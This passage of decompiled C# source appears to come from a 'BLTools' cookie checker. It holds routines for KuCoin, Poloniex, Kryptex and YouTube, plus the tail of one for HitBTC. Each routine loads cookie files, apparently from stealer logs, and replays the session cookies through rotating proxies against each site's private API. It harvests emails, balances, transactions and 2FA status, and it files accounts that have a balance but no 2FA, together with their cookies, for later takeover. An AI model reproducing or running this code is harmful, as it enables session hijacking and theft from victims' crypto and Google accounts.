											"\r\nEmail: ",
											email,
											"\r\n-----Last 10 Transactions-----\r\n",
											text3,
											"\r\n---------------------------\r\n",
											validecook,
											"---------------------------\r\n\r\n"
										}));
										Alphaleonis.Win32.Filesystem.File.AppendAllText(text9 + "\\cookies_" + email + ".txt", validecook);
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + fold + "\\Transactions.txt", string.Concat(new string[]
									{
										link,
										"\r\nEmail: ",
										email,
										"\r\n-----Last 10 Transactions-----\r\n",
										text3,
										"\r\n---------------------------\r\n",
										validecook,
										"---------------------------\r\n\r\n"
									}));
								}
							}
							else if (this.soft)
							{
								base.Dispatcher.Invoke(new MethodInvoker(delegate()
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + fold + "\\NoTransactions.txt", string.Concat(new string[]
									{
										link,
										"\r\nEmail: ",
										email,
										" | Transactions: ",
										trans.Length.ToString(),
										"\r\n---------------------------\r\n",
										validecook,
										"---------------------------\r\n\r\n"
									}));
								}), Array.Empty<object>());
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.hitbtcCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x0600001F RID: 31 RVA: 0x0000C670 File Offset: 0x0000A870
		private string KuCoinChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.AddHeader("Accept", "application/json, text/plain, */*");
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.71 Safari/537.36";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains("kucoin.com") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.kucoin_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ToString().Contains("SESSION"))
						{
							result = "false";
							break;
						}
						string text3 = httpRequest.Get("https://www.kucoin.com/_api/kucoin-web-front/v2/asset/overview?balanceCurrency=BTC&lang=en_US", null).ToString();
						if (text3.Contains("\"success\":true"))
						{
							string text4 = this.resfold + "\\KuCoin";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
							}
							string balance = MainWindow.Pars(text3, "\"data\":{\"totalAssets\":\"", "\"", 0);
							string cur = MainWindow.Pars(text3, "\"balanceCurrency\":\"", "\"", 0);
							if (this.soft)
							{
								if (balance == "0")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\NoBalance.txt", string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										balance,
										" ",
										cur,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								else
								{
									base.Dispatcher.BeginInvoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[KuCoin] : Balance: ",
											balance,
											" ",
											cur,
											"\r\n"
										});
									}), Array.Empty<object>());
									if (MainWindow.kucoin_sfl)
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											balance,
											" ",
											cur,
											"] ",
											folder
										}));
										string text5 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											balance,
											" ",
											cur,
											"] ",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text5))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text5);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											text5,
											"\\",
											balance,
											" ",
											cur,
											".txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nBalance: ",
											balance,
											" ",
											cur,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											text5,
											"\\cookies_",
											balance,
											" ",
											cur,
											".txt"
										}), text);
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Balance.txt", string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										balance,
										" ",
										cur,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Balance\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Balance\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\Balance\\",
										balance,
										" ",
										cur,
										".txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										balance,
										" ",
										cur,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.kucoinCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x06000020 RID: 32 RVA: 0x0000D134 File Offset: 0x0000B334
		private string PoloniexChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.71 Safari/537.36";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains("poloniex.com") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.poloniex_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ToString().Contains("POLOSESSID"))
						{
							result = "false";
							break;
						}
						httpRequest.Referer = "https://poloniex.com/wallet";
						httpRequest.AddHeader("Accept", "application/json, text/plain, */*");
						httpRequest.AddHeader("X-App-Id", "poloniex-web");
						httpRequest.AddHeader("X-Requested-With", "XMLHttpRequest");
						string text3 = httpRequest.Get("https://poloniex.com/private?command=getUserProfile", null).ToString();
						if (text3.Contains("\"userID\""))
						{
							string text4 = this.resfold + "\\Poloniex";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
							}
							string email = "Email: " + MainWindow.Pars(text3, "\"email\":\"", "\"", 0);
							string verif = "Verification: " + MainWindow.Pars(text3, "\"verificationStatus\":\"", "\"", 0);
							string twofa = "2FA: " + MainWindow.Pars(text3, "\"2fa\":", ",", 0) + " | Email2FA: " + MainWindow.Pars(text3, "\"email2fa\":", ",", 0);
							text3 = httpRequest.Get("https://poloniex.com/private?command=returnCompleteBalancesAllAccounts", null).ToString();
							string str = MainWindow.Pars(text3, "{\"exchange\":{", "}", 0);
							string[] array4 = str.Substrings("\"", "\":\"", StringComparison.Ordinal);
							string[] array5 = str.Substrings("\":\"", "\"", StringComparison.Ordinal);
							string blc = string.Empty;
							for (int i = 0; i < array4.Length; i++)
							{
								if (array5[i] != "0.00000000")
								{
									blc = string.Concat(new string[]
									{
										blc,
										array5[i],
										" ",
										array4[i].Replace(",\"", ""),
										"\r\n"
									});
								}
							}
							if (this.soft)
							{
								if (blc == "")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\NoBalance.txt", string.Concat(new string[]
									{
										link,
										"\r\n",
										email,
										"\r\n",
										verif,
										"\r\n",
										twofa,
										"\r\nBalance: 0\r\n\r\n"
									}));
								}
								else
								{
									base.Dispatcher.BeginInvoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[Poloniex] : ",
											email,
											" | ",
											verif,
											" | ",
											twofa,
											" | ",
											blc.Replace("\r\n", " | "),
											"\r\n"
										});
									}), Array.Empty<object>());
									if (MainWindow.poloniex_sfl)
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\",
											folder
										}));
										string text5 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text5))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text5);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(text5 + "\\Balance.txt", string.Concat(new string[]
										{
											link,
											"\r\n",
											email,
											"\r\n",
											verif,
											"\r\n",
											twofa,
											"\r\n-----Balance-----\r\n",
											blc,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
										Alphaleonis.Win32.Filesystem.File.AppendAllText(text5 + "\\cookies_" + email + ".txt", text);
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Balance.txt", string.Concat(new string[]
									{
										link,
										"\r\n",
										email,
										"\r\n",
										verif,
										"\r\n",
										twofa,
										"\r\n-----Balance-----\r\n",
										blc,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (twofa == "2FA: 0 | Email2FA: 0")
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\BalanceNo2FA.txt", string.Concat(new string[]
										{
											link,
											"\r\n",
											email,
											"\r\n",
											verif,
											"\r\n",
											twofa,
											"\r\n-----Balance-----\r\n",
											blc,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
								}
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.poloniexCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x06000021 RID: 33 RVA: 0x0000DCC0 File Offset: 0x0000BEC0
		private string KryptexChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.71 Safari/537.36";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains("kryptex.org") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.kryptex_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ToString().Contains("sessionid"))
						{
							result = "false";
							break;
						}
						httpRequest.Referer = "https://www.kryptex.org/site/balance";
						httpRequest.AddHeader("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8");
						string text3 = httpRequest.Get("https://www.kryptex.org/site/dashboard", null).ToString();
						if (text3.Contains("<h3 class=\"h1 line-normal mb-0\""))
						{
							string text4 = this.resfold + "\\Kryptex";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
							}
							string email = string.Empty;
							string blc = string.Empty;
							string blc2 = string.Empty;
							string res = string.Empty;
							if (text3.Contains("email: '"))
							{
								email = MainWindow.Pars(text3, "email: '", "'", 0);
							}
							else
							{
								email = "Not Found";
							}
							if (text3.Contains("<h3 class=\"h1 line-normal mb-0\">"))
							{
								blc = MainWindow.Pars(text3, "<h3 class=\"h1 line-normal mb-0\">", "<", 0);
							}
							else
							{
								blc = "Not Found";
							}
							if (text3.Contains("<span class=\"h5 font-weight-normal mb-0\">"))
							{
								blc2 = MainWindow.Pars(text3, "<span class=\"h5 font-weight-normal mb-0\">", "<", 0);
							}
							else
							{
								blc2 = "Not Found";
							}
							if (text3.Contains("<span class=\"line-normal\">"))
							{
								res = MainWindow.Pars(text3, "<span class=\"line-normal\">", "</span>", 0);
							}
							else
							{
								res = "Not Found";
							}
							if (this.soft)
							{
								if (blc == "0.00000000 BTC")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\NoBalance.txt", string.Concat(new string[]
									{
										link,
										"\r\n",
										email,
										" | ",
										res,
										" | Balance: ",
										blc,
										" (",
										blc2,
										")\r\n\r\n"
									}));
								}
								else
								{
									base.Dispatcher.BeginInvoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[Kryptex] : ",
											email,
											" | ",
											blc,
											" (",
											blc2,
											") | ",
											res,
											"\r\n"
										});
									}), Array.Empty<object>());
									if (MainWindow.kryptex_sfl)
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											blc,
											"] ",
											folder
										}));
										string text5 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											blc,
											"] ",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text5))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text5);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											text5,
											"\\",
											blc,
											" [",
											email,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\n",
											email,
											" | ",
											res,
											" | Balance: ",
											blc,
											" (",
											blc2,
											")\r\n\r\n"
										}));
										Alphaleonis.Win32.Filesystem.File.AppendAllText(text5 + "\\cookies_" + email + ".txt", text);
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Balance.txt", string.Concat(new string[]
									{
										link,
										"\r\n",
										email,
										" | ",
										res,
										" | Balance: ",
										blc,
										" (",
										blc2,
										")\r\n\r\n"
									}));
									if (!res.Contains(": 0"))
									{
										Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Solutions.txt", string.Concat(new string[]
										{
											link,
											"\r\n",
											email,
											" | ",
											res,
											" | Balance: ",
											blc,
											" (",
											blc2,
											")\r\n\r\n"
										}));
									}
								}
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.kryptexCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x06000022 RID: 34 RVA: 0x0000E820 File Offset: 0x0000CA20
		private string YoutubeChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:96.0) Gecko/20100101 Firefox/96.0";
						}
						string text = string.Empty;
						CookieDictionary cookieDictionary = new CookieDictionary(false);
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && (text2.Split(new char[]
									{
										'\t'
									})[0].Contains("youtube.com") || text2.Split(new char[]
									{
										'\t'
									})[0].Contains(".google.com")))
									{
										if (text2.Split(new char[]
										{
											'\t'
										})[0].Contains("youtube.com") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
										{
											'\t'
										})[5]))
										{
											httpRequest.Cookies.Add(text2.Split(new char[]
											{
												'\t'
											})[5], text2.Split(new char[]
											{
												'\t'
											})[6]);
										}
										if (text2.Split(new char[]
										{
											'\t'
										})[0].Contains(".google.com") && !cookieDictionary.ContainsKey(text2.Split(new char[]
										{
											'\t'
										})[5]))
										{
											cookieDictionary.Add(text2.Split(new char[]
											{
												'\t'
											})[5], text2.Split(new char[]
											{
												'\t'
											})[6]);
										}
										if (MainWindow.youtube_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
